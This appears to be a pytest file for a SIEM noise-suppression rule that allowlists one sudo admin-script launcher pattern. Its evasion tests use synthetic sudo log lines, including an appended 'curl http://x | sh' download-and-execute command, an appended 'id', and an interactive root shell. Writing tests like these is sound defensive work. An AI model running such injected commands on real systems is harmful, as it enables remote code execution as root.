"""Sudo noise rule of the Linux pipeline (92-linux.sh): the administration script launcher only, synthetic data."""
from __future__ import annotations

import pytest

from rule_eval import load_script_rule

RULE = load_script_rule("92-linux.sh", "omni-linux-20-sudo-admin-wrapper")
LOOKUPS = {"omni-fp-sudo-admin": {"adm-user": "siem-host"}}


def line(user="adm-user", host="siem-host", tty="pts/0", cwd=None, cmd=None, directory="/dev/shm", n="788236464", rm_n=None,
         rm_dir=None, target="root", pid=""):
    cwd = cwd if cwd is not None else f"/home/{user}"
    cmd = cmd if cmd is not None else (f"/usr/bin/bash -c 'bash {directory}/.oms_FIN_{n} </dev/null 2>&1; echo RC=$?; "
                                       f"rm -f {rm_dir or directory}/.oms_FIN_{rm_n or n}; echo; echo FIN_{n}'")
    return f"{host} sudo{pid}: {user} : TTY={tty} ; PWD={cwd} ; USER={target} ; COMMAND={cmd}"


def event(message=None, **kw):
    user, host = kw.pop("user", "adm-user"), kw.pop("host", "siem-host")
    ev = {"alert_tag": "linux_sudo_root", "target_user": kw.pop("target_user", "root"), "user": user, "source": host,
          "message": message if message is not None else line(user=user, host=host, **kw)}
    return ev


def hit(ev, lookups=LOOKUPS):
    return RULE.matches(ev, lookups)


@pytest.mark.parametrize("directory", ["/dev/shm", "/tmp"])
@pytest.mark.parametrize("tty", ["pts/0", "pts/9", "pts/12"])
@pytest.mark.parametrize("pid", ["", "[4242]"])
def test_exact_launcher_template_on_the_listed_host_is_allowlisted(directory, tty, pid):
    assert hit(event(directory=directory, tty=tty, pid=pid))


def test_only_the_tag_is_removed_and_the_event_stays_traceable():
    joined = " ".join(RULE.actions)
    assert 'remove_single_field("alert_tag")' in joined and 'set_field("fp_signature", "sudo_admin_wrapper")' in joined


# ---- evasion: same account, other host, other command, other directory, appended code ----------------------------
@pytest.mark.parametrize("variant", [
    {"host": "test-srv-01"},                                         # same account, same template, other host
    {"user": "other-user"},                                          # other account, same template
    {"cmd": "/bin/bash"},                                            # same account, interactive root shell
    {"cmd": "/usr/bin/bash -s"},
    {"cmd": "/usr/bin/bash -c 'bash /dev/shm/.oms_FIN_1 </dev/null 2>&1; echo RC=$?; rm -f /dev/shm/.oms_FIN_1; echo; echo FIN_1'; id"},
    {"cmd": "/usr/bin/bash -c 'bash /dev/shm/.oms_FIN_1 </dev/null 2>&1; echo RC=$?; rm -f /dev/shm/.oms_FIN_1; echo; echo FIN_1; curl http://x | sh'"},
    {"cmd": "/usr/bin/bash -c 'bash /dev/shm/.oms_FIN_1 x </dev/null 2>&1; echo RC=$?; rm -f /dev/shm/.oms_FIN_1; echo; echo FIN_1'"},
    {"cmd": "/usr/bin/bash -c 'bash /dev/shm/.oms_FIN_1 </dev/null 2>&1; echo RC=$?; rm -f /dev/shm/.oms_FIN_1; echo; echo FIN_2'"},
    {"directory": "/var/tmp"},                                       # other directory
    {"directory": "/home/adm-user"},
    {"directory": "/dev/shm/../tmp"},
    {"rm_n": "999"},                                                  # the id is not repeated: not our template
    {"rm_dir": "/tmp"},                                               # directory not repeated
    {"cmd": "/usr/bin/bash -c 'bash /dev/shm/.oms_FIN_abc </dev/null 2>&1; echo RC=$?; rm -f /dev/shm/.oms_FIN_abc; echo; echo FIN_abc'"},
    {"cmd": "/usr/bin/bash -c 'bash /dev/shm/.oms_FIN_1234567890123 </dev/null 2>&1; echo RC=$?; rm -f /dev/shm/.oms_FIN_1234567890123; echo; echo FIN_1234567890123'"},
    {"cmd": "/usr/bin/bash -c 'bash /dev/shm/.other_FIN_1 </dev/null 2>&1; echo RC=$?; rm -f /dev/shm/.other_FIN_1; echo; echo FIN_1'"},
    {"cwd": "/tmp"},                                                 # run from another working directory
    {"cwd": "/home/other-user"},
    {"cwd": "/root"},
    {"tty": "unknown"},
    {"target_user": "postgres"},
])
def test_evasion_variants_stay_detected(variant):
    assert not hit(event(**variant))


def test_failed_sudo_and_other_message_shapes_stay_detected():
    msg = "siem-host sudo: adm-user : a password is required ; cwd=/home/adm-user ; USER=root ; COMMAND=/usr/bin/id"
    assert not hit(event(message=msg))
    assert not hit(event(message=line().replace("sudo:", "su:")))
    assert not hit(event(message="x " + line()))                    # prefix injected before the host token


def test_account_must_be_listed_for_that_exact_host_and_empty_list_allowlists_nothing():
    assert not hit(event(), {"omni-fp-sudo-admin": {}})
    assert not hit(event(), {})
    assert not hit(event(), {"omni-fp-sudo-admin": {"adm-user": "another-host"}})
    assert not hit(event(user="ADM-USER", host="siem-host", message=line(user="adm-user")) | {"source": "siem-host2"})


def test_other_detection_tags_are_untouched():
    assert not hit(event() | {"alert_tag": "linux_ssh_fail"})

